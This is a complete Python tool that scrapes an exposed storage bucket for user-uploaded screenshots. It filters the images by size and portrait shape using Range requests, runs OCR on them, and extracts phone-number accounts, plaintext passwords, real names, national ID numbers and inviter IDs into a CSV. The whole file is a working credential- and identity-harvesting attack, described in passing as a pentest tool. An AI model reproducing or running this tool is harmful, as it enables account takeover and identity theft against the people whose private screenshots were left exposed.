#!/usr/bin/env python3
"""Harvest plaintext credentials from user-uploaded screenshots in an exposed bucket.

Input: TSV listing of "key\t<size>" per line (built by paginating
  GET /<prefix>/<bucket>/?marker=<lastKey>
and writing every <Key>/<Size> pair).

Usage:
  python3 bucket_shot_harvest.py keys.tsv https://file.example.com/hds \
      --min-size 300000 --max-size 600000 --threads 4 --out hits.csv

Only downloads full objects for candidates that are in the size band AND portrait
(h > w*1.7, w < 1600); the size check uses an 8KB Range request (HTTP 206).
Requires: requests, Pillow, rapidocr_onnxruntime (run inside the pentest venv).
"""
import argparse
import csv
import io
import os
import queue
import re
import threading

import requests
from PIL import Image

PHONE = re.compile(r'(?<!\d)(1[3-9]\d{9})(?!\d)')
PASSWORD = re.compile(r'(?:登录密码|密码)\s*([A-Za-z0-9!@#$%^&*._-]{4,24})')
NAME = re.compile(r'姓名\s*([\u4e00-\u9fa5]{2,5})')
IDCARD = re.compile(r'(\d{17}[\dXx])')
INVITER = re.compile(r'推荐人\s*ID\s*(\d+)')
HIT_MARKS = ('密码', '注册', '登录')


def load_listing(path, lo, hi):
    keys = []
    with open(path, encoding='utf-8') as f:
        for line in f:
            parts = line.rstrip('\n').split('\t')
            if len(parts) != 2 or not parts[1].isdigit():
                continue
            size = int(parts[1])
            if lo <= size <= hi:
                keys.append(parts[0])
    return keys


def dimensions(session, url):
    """Return (w, h) from the first 8KB; (0, 0) if unreadable."""
    try:
        r = session.get(url, headers={'Range': 'bytes=0-8191'}, timeout=15)
        im = Image.open(io.BytesIO(r.content))
        return im.size
    except Exception:
        return (0, 0)


def worker(q, base, writer, out_file, lock, done, ocr):
    session = requests.Session()
    session.headers.update({'User-Agent': 'Mozilla/5.0'})
    tmp = f'/tmp/bucket_shot_{threading.get_ident()}.img'
    while True:
        try:
            key = q.get_nowait()
        except queue.Empty:
            return
        url = f'{base.rstrip("/")}/{key}'
        try:
            w, h = dimensions(session, url)
            if not (h > w * 1.7 and w < 1600):
                continue
            r = session.get(url, timeout=25)
            with open(tmp, 'wb') as fh:
                fh.write(r.content)
            res, _ = ocr(tmp)
            text = ' '.join(t for _, t, _ in (res or []))
        except Exception:
            continue
        with lock:
            done[0] += 1
            if done[0] % 100 == 0:
                print(f'scanned {done[0]}', flush=True)
        if not any(m in text for m in HIT_MARKS):
            continue
        acc = PHONE.search(text)
        pwd = PASSWORD.search(text)
        if not (acc and pwd):
            continue
        nm = NAME.search(text)
        idc = IDCARD.search(text)
        inv = INVITER.search(text)
        with lock:
            writer.writerow([key, acc.group(1), pwd.group(1),
                             nm.group(1) if nm else '', idc.group(1) if idc else '',
                             inv.group(1) if inv else '', text[:250]])
            out_file.flush()
            print(f'HIT {key[:8]} {acc.group(1)[:3]}****', flush=True)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('listing', help='TSV: key<TAB>size')
    ap.add_argument('base_url', help='e.g. https://file.example.com/hds')
    ap.add_argument('--min-size', type=int, default=300000)
    ap.add_argument('--max-size', type=int, default=600000)
    ap.add_argument('--threads', type=int, default=4)
    ap.add_argument('--limit', type=int, default=0)
    ap.add_argument('--out', default='bucket_hits.csv')
    args = ap.parse_args()

    from rapidocr_onnxruntime import RapidOCR

    keys = load_listing(args.listing, args.min_size, args.max_size)
    if args.limit:
        keys = keys[:args.limit]
    print(f'candidates {len(keys)}', flush=True)
    if not keys:
        return

    out_file = open(args.out, 'a', newline='', encoding='utf-8')
    writer = csv.writer(out_file)
    if os.path.getsize(args.out) == 0:
        writer.writerow(['key', 'account', 'password', 'real_name', 'id_card', 'inviter', 'raw'])

    q = queue.Queue()
    for k in keys:
        q.put(k)
    lock = threading.Lock()
    done = [0]
    threads = []
    for _ in range(args.threads):
        ocr = RapidOCR()  # one instance per worker: not thread-safe, ~hundreds of MB each
        t = threading.Thread(target=worker, args=(q, args.base_url, writer, out_file, lock, done, ocr))
        t.start()
        threads.append(t)
    for t in threads:
        t.join()
    out_file.close()
    print(f'DONE scanned {done[0]}')


if __name__ == '__main__':
    main()
